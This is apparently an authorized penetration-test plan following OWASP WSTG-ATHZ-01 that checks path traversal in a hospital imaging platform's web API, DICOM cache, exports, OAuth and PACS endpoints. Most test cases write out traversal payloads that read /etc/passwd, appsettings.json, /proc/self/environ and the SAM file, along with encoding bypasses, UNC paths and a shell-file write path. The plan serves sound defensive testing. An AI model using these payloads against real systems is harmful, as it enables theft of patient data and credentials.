# WSTG-ATHZ-01: Testing Directory Traversal/Path Traversal
## Test Cases for Project Phoenix (Qardia CaaS v10.5)

---

## PRECONDITIONS

All test cases assume:
1. **Access Level**: Authenticated user with valid Active Directory credentials
2. **Test Environment**: On-premise deployment on Docker (ports 5100, 5200)
3. **Network Access**: Internal hospital network access to `host.docker.internal:5100` and `host.docker.internal:5200`
4. **Proxy Setup**: Burp Suite or OWASP ZAP configured to intercept HTTP traffic
5. **Test Scope**: Black-box and Gray-box testing within authorization boundaries
6. **Known Endpoints**: Based on reconnaissance findings (see recon-findings.md)

---

## TEST CASES

### TC-01: File Parameter Enumeration in Static Asset Requests

**Test Name**: Identify File-Related Parameters in Static Asset Endpoints

**Objective**: Enumerate input vectors that accept file paths or references in static asset delivery mechanisms

**Target Component(s)**:
- Port 5100: `/assets/favicon.ico`, `/assets/logo.svg`, `/styles/authentication.css`, `/js/authentication/login.js`, `/util.js`, `/application.js`
- Port 5200: `/alive` endpoint
- Project Phoenix Web API (serves GUI/snapshots to browser)

**Test Type**: Black-Box

**Test Steps**:
1. Authenticate to the application using valid AD credentials
2. Using Burp Suite, intercept all requests to static assets (`/assets/*`, `/styles/*`, `/js/*`)
3. Examine request parameters, headers, and cookies for file-related parameters such as:
   - Query parameters: `?file=`, `?path=`, `?template=`, `?resource=`, `?doc=`, `?img=`, `?asset=`
   - Cookie values referencing files or paths
4. Test authenticated endpoints serving dynamic content:
   ```
   GET /swagger/index.html HTTP/1.1
   Host: host.docker.internal:5200
   Cookie: [auth_cookie]
   ```
5. Examine PDF/XML/CSV download functionality (Client File System data flow):
   - Intercept download requests for reports/exports
   - Look for parameters like `?filename=`, `?report=`, `?export=`
6. Document all parameters that appear to reference file paths or resources

**Expected Result**: 
- No file path parameters should be exposed in URLs without proper validation
- If file parameters exist, they should be enumerated for further testing

**Tools**: Burp Suite, OWASP ZAP, Browser Developer Tools

---

### TC-02: Configuration File Access via Path Traversal

**Test Name**: Attempt Unauthorized Access to Server Configuration Files

**Objective**: Test if application allows reading server configuration files through path traversal

**Target Component(s)**:
- Server File System (Configuration File storage)
- Project Phoenix Web API (reads configuration files per DFD)
- Any endpoint accepting file-related parameters (discovered in TC-01)

**Test Type**: Black-Box

**Test Steps**:
1. Identify any endpoint accepting file path parameters from TC-01
2. If no parameters found, test common configuration endpoints:
   ```
   GET /options HTTP/1.1
   Host: host.docker.internal:5100
   ```
3. Attempt path traversal payloads targeting ASP.NET Core configuration files:
   ```
   GET /endpoint?file=../appsettings.json HTTP/1.1
   GET /endpoint?file=../../appsettings.Production.json
   GET /endpoint?file=../../../../etc/passwd (for Linux container)
   GET /endpoint?file=..%2f..%2fappsettings.json (URL encoded)
   GET /endpoint?file=..%252f..%252fappsettings.json (double encoded)
   ```
4. Test for Windows path separators (since ASP.NET Core):
   ```
   GET /endpoint?file=..\..\\appsettings.json
   GET /endpoint?file=%2e%2e%5cappsettings.json
   ```
5. Attempt to access Docker-specific configuration:
   ```
   GET /endpoint?file=../../../../proc/self/environ
   GET /endpoint?file=../../../../proc/self/cmdline
   ```
6. Monitor responses for:
   - Configuration file content disclosure
   - Error messages revealing file system structure
   - Different response codes/sizes indicating successful file access

**Expected Result**: 
- Application should reject all traversal attempts
- Should return generic error without revealing file system structure
- Configuration files should remain inaccessible from web endpoints

**Tools**: Burp Suite Repeater, curl

---

### TC-03: DICOM Cache Access via Path Traversal

**Test Name**: Attempt Unauthorized Access to Temporary DICOM Files

**Objective**: Test if attackers can access other patients' DICOM files stored in temporary cache

**Target Component(s)**:
- Server File System (Temporary DICOM cache)
- Storage Service (reads/writes DICOM files to cache)
- Studylist Service (retrieves study information)
- Project Phoenix Web API (serves study data to browser)

**Test Type**: Black-Box

**Test Steps**:
1. As an authenticated user, load a valid study through the normal workflow
2. Intercept the request that retrieves DICOM images:
   ```
   GET /api/studies/{studyId}/images/{imageId} HTTP/1.1
   Host: host.docker.internal:5200
   ```
3. Note the format of `studyId` and `imageId` parameters
4. Attempt path traversal in these parameters:
   ```
   GET /api/studies/../../../tmp/dicom/other_patient/image.dcm HTTP/1.1
   GET /api/studies/../../dicom_cache/study123/image.dcm
   GET /api/studies/%2e%2e%2f%2e%2e%2fdicom_cache/patient_data
   ```
5. Test if imageId parameter is vulnerable:
   ```
   GET /api/studies/{validStudyId}/images/../../../../tmp/sensitive.dcm
   GET /api/studies/{validStudyId}/images/..%2f..%2fcache%2fother_study.dcm
   ```
6. Attempt to enumerate cache directory structure:
   ```
   GET /api/studies/./ HTTP/1.1
   GET /api/studies/../ HTTP/1.1
   ```
7. Check responses for:
   - Access to unauthorized DICOM files
   - Directory listings
   - Error messages revealing cache paths

**Expected Result**:
- All path traversal attempts should be blocked
- Users should only access DICOM files for studies they are authorized to view
- No directory traversal should reveal cache structure
- Patient data separation must be enforced (CRITICAL for HIPAA/GDPR)

**Tools**: Burp Suite Repeater, Intruder with traversal wordlist

---

### TC-04: Log File Access via Administrative Endpoints

**Test Name**: Attempt to Read System Logs via Path Traversal

**Objective**: Test if log file access can be exploited to read arbitrary server files

**Target Component(s)**:
- Server File System (Log files)
- Project Phoenix Web API (writes log files)
- `/admin` endpoint (discovered on ports 5100 and 5200)
- Human Administrator role (reads/writes log files per DFD)

**Test Type**: Black-Box

**Test Steps**:
1. Attempt to access admin endpoint with authentication:
   ```
   GET /admin HTTP/1.1
   Host: host.docker.internal:5200
   Cookie: [auth_cookie]
   ```
2. If admin panel is accessible, look for log viewing functionality
3. Intercept any log file requests and test path traversal:
   ```
   GET /admin/logs?file=application.log HTTP/1.1
   GET /admin/logs?file=../appsettings.json
   GET /admin/logs?file=../../../../../../etc/passwd
   GET /admin/logs?file=%2e%2e%2f%2e%2e%2fweb.config
   ```
4. Test for null byte injection (legacy ASP.NET):
   ```
   GET /admin/logs?file=../web.config%00.log
   ```
5. Test Unicode encoding bypasses:
   ```
   GET /admin/logs?file=..%c0%afappsettings.json
   ```
6. Attempt to access Kestrel/ASP.NET Core logs:
   ```
   GET /admin/logs?file=../../../../var/log/kestrel.log
   GET /admin/logs?file=../../logs/qardia-error.log
   ```

**Expected Result**:
- Log viewing should be restricted to designated log directory only
- No path traversal should allow access to system files
- Admin functionality should enforce strict authorization
- Proper input validation should block all traversal sequences

**Tools**: Burp Suite, curl

---

### TC-05: PDF/XML/CSV Export File Name Manipulation

**Test Name**: Test File Download Functionality for Path Traversal

**Objective**: Verify that file export/download features cannot be exploited to access arbitrary files

**Target Component(s)**:
- Web Browser (downloads PDF, XML, CSV files per DFD)
- Project Phoenix Web API (generates exports)
- Client File System (destination for downloads)

**Test Type**: Black-Box

**Test Steps**:
1. Trigger a legitimate export function (PDF report, XML export, CSV data)
2. Intercept the download request:
   ```
   GET /api/export?format=pdf&studyId=123 HTTP/1.1
   ```
3. Look for filename or path parameters and test traversal:
   ```
   GET /api/export?format=pdf&filename=../../appsettings.json
   GET /api/export?filename=../../../../etc/passwd&format=pdf
   GET /api/export?template=../../templates/admin_report.xml
   ```
4. Test if the export uses template files that can be traversed:
   ```
   GET /api/export?template=../../../sensitive_template.pdf
   GET /api/export?template=%2e%2e%2fsystem%2fconfig.xml
   ```
5. Attempt to read source code files:
   ```
   GET /api/export?filename=../../Controllers/ExportController.cs
   GET /api/export?filename=../../../../Program.cs
   ```
6. Check if Content-Disposition header can be manipulated to traverse:
   ```
   POST /api/export HTTP/1.1
   Content-Type: application/json
   
   {"filename": "../../../sensitive.pdf"}
   ```

**Expected Result**:
- Export functionality should only generate intended report files
- Filename parameters should be validated against whitelist
- No arbitrary file access should be possible
- Files outside export directory should be inaccessible

**Tools**: Burp Suite, curl

---

### TC-06: OAuth/OIDC Endpoint Path Traversal

**Test Name**: Test OAuth/OIDC Authentication Flows for File Inclusion

**Objective**: Verify OAuth endpoints do not expose path traversal vulnerabilities

**Target Component(s)**:
- Authentication Service (processes auth info)
- `/oauth/authorize`, `/oauth/token`, `/oauth/revoke` (Port 5100)
- `/oidc/register` (Port 5100)
- `/.well-known/openid-configuration` (Port 5100)

**Test Type**: Black-Box

**Test Steps**:
1. Examine OAuth authorization flow for file-related parameters:
   ```
   GET /oauth/authorize?response_type=code&client_id=qardia&redirect_uri=... HTTP/1.1
   ```
2. Test if `redirect_uri` can be used for path traversal:
   ```
   GET /oauth/authorize?redirect_uri=file:///etc/passwd
   GET /oauth/authorize?redirect_uri=../../admin/dashboard
   ```
3. Test OIDC configuration endpoint for traversal:
   ```
   GET /.well-known/openid-configuration/../../../../appsettings.json HTTP/1.1
   GET /.well-known/../../../config/secrets.json
   ```
4. Attempt traversal in token endpoint parameters:
   ```
   POST /oauth/token HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   
   grant_type=authorization_code&code=../../sensitive_file
   ```
5. Test OIDC registration for file inclusion:
   ```
   POST /oidc/register HTTP/1.1
   Content-Type: application/json
   
   {"logo_uri": "file:///etc/passwd"}
   ```

**Expected Result**:
- OAuth/OIDC endpoints should validate all parameters strictly
- No file protocol handlers should be accepted
- Path traversal sequences should be rejected
- redirect_uri should be validated against whitelist

**Tools**: Burp Suite, OAuth/OIDC testing tools

---

### TC-07: Swagger API Documentation Path Traversal

**Test Name**: Test Swagger Endpoint for Documentation File Traversal

**Objective**: Verify Swagger documentation endpoint does not expose file system access

**Target Component(s)**:
- `/swagger/index.html` (Ports 5100 and 5200, requires auth)
- Project Phoenix Web API

**Test Type**: Black-Box

**Test Steps**:
1. Access Swagger documentation with valid authentication:
   ```
   GET /swagger/index.html HTTP/1.1
   Host: host.docker.internal:5200
   Cookie: [auth_cookie]
   ```
2. Examine if Swagger serves specification files via parameters:
   ```
   GET /swagger/v1/swagger.json HTTP/1.1
   ```
3. Test for path traversal in specification file requests:
   ```
   GET /swagger/../../appsettings.json HTTP/1.1
   GET /swagger/../config/database.json
   GET /swagger/%2e%2e%2fweb.config
   ```
4. Check if custom Swagger UI parameters exist:
   ```
   GET /swagger/index.html?url=../../../../etc/passwd
   GET /swagger/index.html?configUrl=../../secrets.json
   ```
5. Test static file serving in Swagger directory:
   ```
   GET /swagger/../../bin/Qardia.dll
   GET /swagger/../../../Program.cs
   ```

**Expected Result**:
- Swagger should only serve intended API documentation
- No path traversal should access configuration or source files
- File requests should be restricted to Swagger directory
- Unauthorized file access should return 403/404

**Tools**: Burp Suite, curl

---

### TC-08: Cookie-Based Path Traversal (CSRF Token Cookie)

**Test Name**: Test Cookie Values for File Path Injection

**Objective**: Verify cookie values are not used unsafely for file operations

**Target Component(s)**:
- Authentication Service
- Cookie: `X_CSRF-TOKEN-Qardia.Authentication`

**Test Type**: Black-Box

**Test Steps**:
1. Capture the CSRF token cookie:
   ```
   Cookie: X_CSRF-TOKEN-Qardia.Authentication=<token_value>; path=/; samesite=strict; httponly
   ```
2. Test if cookie value is used in file operations by injecting traversal:
   ```
   Cookie: X_CSRF-TOKEN-Qardia.Authentication=../../../../etc/passwd
   ```
3. Test encoded traversal sequences:
   ```
   Cookie: X_CSRF-TOKEN-Qardia.Authentication=%2e%2e%2f%2e%2e%2fconfig.json
   ```
4. Monitor for:
   - Error messages referencing file paths
   - Different application behavior indicating file access
   - Log file entries (if accessible) showing traversal attempts
5. Test if custom cookies are set during normal operation that might reference templates or resources:
   ```
   Cookie: TEMPLATE=../../../../admin/template.html
   Cookie: RESOURCE=../../sensitive/data.xml
   ```

**Expected Result**:
- Cookie values should never be used directly in file operations
- Traversal sequences in cookies should be sanitized or rejected
- No file system errors should leak from cookie manipulation
- Application should maintain security regardless of cookie content

**Tools**: Burp Suite, Cookie Editor browser extension

---

### TC-09: UNC Path and Windows Device Namespace Injection (ASP.NET Specific)

**Test Name**: Test for Windows-Specific Path Traversal Vectors

**Objective**: Verify protection against Windows UNC paths and device namespace attacks

**Target Component(s)**:
- All endpoints accepting file parameters
- ASP.NET Core backend running on Windows (per Kestrel web server)

**Test Type**: Black-Box

**Test Steps**:
1. For any endpoint accepting file parameters (from TC-01), test UNC paths:
   ```
   GET /endpoint?file=\\host.docker.internal\share\file.txt HTTP/1.1
   GET /endpoint?file=\\192.168.65.254\c$\config.json
   GET /endpoint?file=\\?\C:\sensitive\data.xml
   ```
2. Test Windows device namespace:
   ```
   GET /endpoint?file=\\.\GLOBALROOT\Device\HarddiskVolume1\appsettings.json
   GET /endpoint?file=\\.\CdRom0\autorun.inf
   ```
3. Test Windows-specific path normalization bypasses:
   ```
   GET /endpoint?file=config.json........ HTTP/1.1
   GET /endpoint?file=config.json<<<>>> 
   GET /endpoint?file=config.json"""""
   GET /endpoint?file=./././config.json
   GET /endpoint?file=nonexistent/../config.json
   ```
4. Monitor for:
   - SMB authentication attempts (network sniffing)
   - Unexpected file access
   - Error messages revealing Windows paths (e.g., `C:\inetpub\...`)

**Expected Result**:
- UNC paths should be rejected
- Device namespace references should be blocked
- Windows path normalization quirks should not bypass validation
- No SMB credential leakage should occur

**Tools**: Burp Suite, Wireshark (for SMB monitoring), Windows-specific payload lists

---

### TC-10: License Server Interaction Path Traversal

**Test Name**: Test License Validation for File Path Injection

**Objective**: Verify license request/response handling does not introduce traversal vulnerabilities

**Target Component(s)**:
- Project Phoenix Web API (license request data flow)
- License Server (external entity)
- Any license-related endpoints

**Test Type**: Black-Box

**Test Steps**:
1. Identify license validation endpoints through reconnaissance:
   ```
   GET /api/license/validate HTTP/1.1
   GET /api/license/check HTTP/1.1
   ```
2. Intercept license request and examine parameters:
   ```
   POST /api/license/validate HTTP/1.1
   Content-Type: application/json
   
   {"license_file": "license.lic"}
   ```
3. Test path traversal in license file parameters:
   ```
   {"license_file": "../../appsettings.json"}
   {"license_file": "../../../../etc/passwd"}
   {"license_file": "%2e%2e%2fconfig%2fsecrets.json"}
   ```
4. Test if license response contains file paths that can be manipulated
5. Attempt to point license validation to arbitrary files:
   ```
   {"license_path": "/app/config/sensitive.xml"}
   ```

**Expected Result**:
- License file paths should be restricted to designated directory
- No arbitrary file reading through license validation
- License parameters should be validated strictly
- External license server communication should not expose file paths

**Tools**: Burp Suite, curl

---

### TC-11: Error Message Information Disclosure via Traversal

**Test Name**: Induce Errors to Reveal File System Structure

**Objective**: Test if path traversal attempts leak file system information through error messages

**Target Component(s)**:
- All components (system-wide test)
- Error handling mechanisms

**Test Type**: Black-Box

**Test Steps**:
1. For each endpoint discovered, send malformed traversal payloads:
   ```
   GET /api/endpoint?file=../../../<invalid_path> HTTP/1.1
   ```
2. Test various invalid path combinations to trigger errors:
   ```
   ?file=/etc/passwd
   ?file=C:\Windows\System32\config\SAM
   ?file=../../../../nonexistent/../../../etc/passwd
   ```
3. Analyze error responses for information disclosure:
   - Full file system paths (e.g., `/app/wwwroot/...`)
   - Directory structure hints
   - File existence confirmation (different errors for existing vs non-existing)
   - Stack traces revealing code paths
4. Test with custom error headers:
   ```
   X-Original-URL: /../../../etc/passwd
   X-Rewrite-URL: /../config.json
   ```
5. Document all information disclosed through error messages

**Expected Result**:
- Error messages should be generic and not reveal file paths
- No stack traces should be exposed in production
- File existence should not be determinable from error differences
- Error handling should follow OWASP recommendations (WSTG-ERRH-01/02)

**Tools**: Burp Suite Intruder, custom error analysis scripts

---

### TC-12: PACS Integration Path Traversal

**Test Name**: Test PACS Query/Retrieve for File Path Injection

**Objective**: Verify PACS integration does not allow file system access beyond DICOM data

**Target Component(s)**:
- Storage Service (Query/Retrieve/Store with PACS)
- PACS server (external entity)
- DICOM-related endpoints

**Test Type**: Gray-Box

**Test Steps**:
1. Identify DICOM C-FIND/C-GET/C-MOVE endpoints or REST API equivalents:
   ```
   POST /api/pacs/query HTTP/1.1
   POST /api/storage/retrieve HTTP/1.1
   ```
2. Intercept a legitimate DICOM query request
3. Test if file paths can be injected into DICOM query parameters:
   ```
   {"StudyInstanceUID": "../../../../../../etc/passwd"}
   {"SeriesInstanceUID": "../config/appsettings.json"}
   {"SOPInstanceUID": "%2e%2e%2fsecrets.json"}
   ```
4. Test path traversal in PACS retrieve operations:
   ```
   POST /api/storage/retrieve HTTP/1.1
   {"study_id": "valid_study", "destination": "../../sensitive/"}
   ```
5. Monitor if DICOM file storage can write to arbitrary locations:
   ```
   POST /api/storage/store HTTP/1.1
   {"file_path": "../../../../var/www/shell.dcm"}
   ```
6. Check DICOM C-STORE operations for path injection

**Expected Result**:
- DICOM identifiers should be validated strictly
- File storage should be restricted to DICOM cache directory
- No arbitrary file write/read through PACS integration
- DICOM file paths should be sanitized

**Tools**: DICOM testing tools (dcm4che, pydicom), Burp Suite

---

## COVERAGE MATRIX

| WSTG-ATHZ-01 Objective | Test Case(s) | Status |
|------------------------|--------------|--------|
| Identify injection points that pertain to path traversal | TC-01 | ✓ |
| Assess bypassing techniques (URL encoding) | TC-02, TC-06, TC-07 | ✓ |
| Assess bypassing techniques (double encoding) | TC-02 | ✓ |
| Assess bypassing techniques (Unicode/UTF-8) | TC-04 | ✓ |
| Assess bypassing techniques (null bytes) | TC-04 | ✓ |
| Assess bypassing techniques (Windows-specific) | TC-09 | ✓ |
| Test configuration file access | TC-02 | ✓ |
| Test sensitive data access (DICOM cache) | TC-03 | ✓ |
| Test log file access | TC-04 | ✓ |
| Test dynamic file operations (exports) | TC-05 | ✓ |
| Test cookie-based file references | TC-08 | ✓ |
| Identify the extent of path traversal | All TCs | ✓ |
| Test error message information disclosure | TC-11 | ✓ |

---

## COMPONENTS TESTED

### Covered Components:
1. ✓ Project Phoenix Web API (primary attack surface)
2. ✓ Authentication Service (OAuth/OIDC endpoints)
3. ✓ Storage Service (DICOM operations)
4. ✓ Studylist Service (study retrieval)
5. ✓ Server File System (Configuration, Cache, Logs)
6. ✓ Static Asset Delivery
7. ✓ Export/Download Functionality
8. ✓ Administrative Endpoints
9. ✓ API Documentation (Swagger)
10. ✓ License Validation

### Not Tested (Out of Scope for ATHZ-01):
- ✗ Active Directory integration (authentication mechanism testing → WSTG-ATHN)
- ✗ Session management (→ WSTG-SESS)
- ✗ CSRF token validation logic (→ WSTG-SESS-05)
- ✗ Encryption of data in transit (→ WSTG-CRYP-01, but noted: TLS not configured)
- ✗ Client-side vulnerabilities (→ WSTG-CLNT)
- ✗ US modality integration (external imaging device, minimal attack surface from web app perspective)

---

## GAPS AND LIMITATIONS

### Identified Gaps:
1. **Limited Endpoint Discovery**: Without source code access or comprehensive API documentation, some endpoints may remain undiscovered
2. **DICOM Protocol Testing**: Full DICOM C-FIND/C-MOVE/C-STORE testing requires specialized tools and may need gray-box access
3. **Business Logic**: Path traversal in complex business workflows (e.g., multi-step analysis processes) may require deeper application knowledge
4. **Rate Limiting**: Extensive fuzzing may be limited by application rate limiting or WAF (if present)

### Testing Limitations:
1. **Docker Environment**: Testing on `host.docker.internal` may have different file system structure than production Windows servers
2. **Authentication Dependency**: All testing requires valid AD credentials; testing unauthenticated surfaces is limited
3. **PACS Integration**: Full PACS testing requires access to actual PACS server, which may not be available in test environment
4. **Client-Side File Operations**: Testing file copy operations from Client File System (per DFD) requires end-user interaction testing

### Assumptions:
1. ASP.NET Core backend is running on Linux (Docker container), though Windows-specific tests (TC-09) are included for completeness
2. Application follows standard ASP.NET Core file organization patterns
3. File-based storage is used per system documentation (no SQL/NoSQL database)
4. DICOM files are temporarily cached on server file system before PACS storage

### Recommendations:
1. **Gray-Box Follow-Up**: Source code review (TC-12 style) should be performed for all file operation code paths
2. **Encoding Variations**: Expand encoding fuzzing with comprehensive wordlists (DotDotPwn, SecLists)
3. **Platform Verification**: Confirm actual OS platform and adjust testing accordingly
4. **Integration Testing**: Test path traversal in PACS/AD integration points with gray-box access
5. **Compliance**: Given healthcare context (HIPAA/GDPR), TC-03 (patient data isolation) is CRITICAL and should receive thorough manual + automated testing

---

**End of Test Cases**
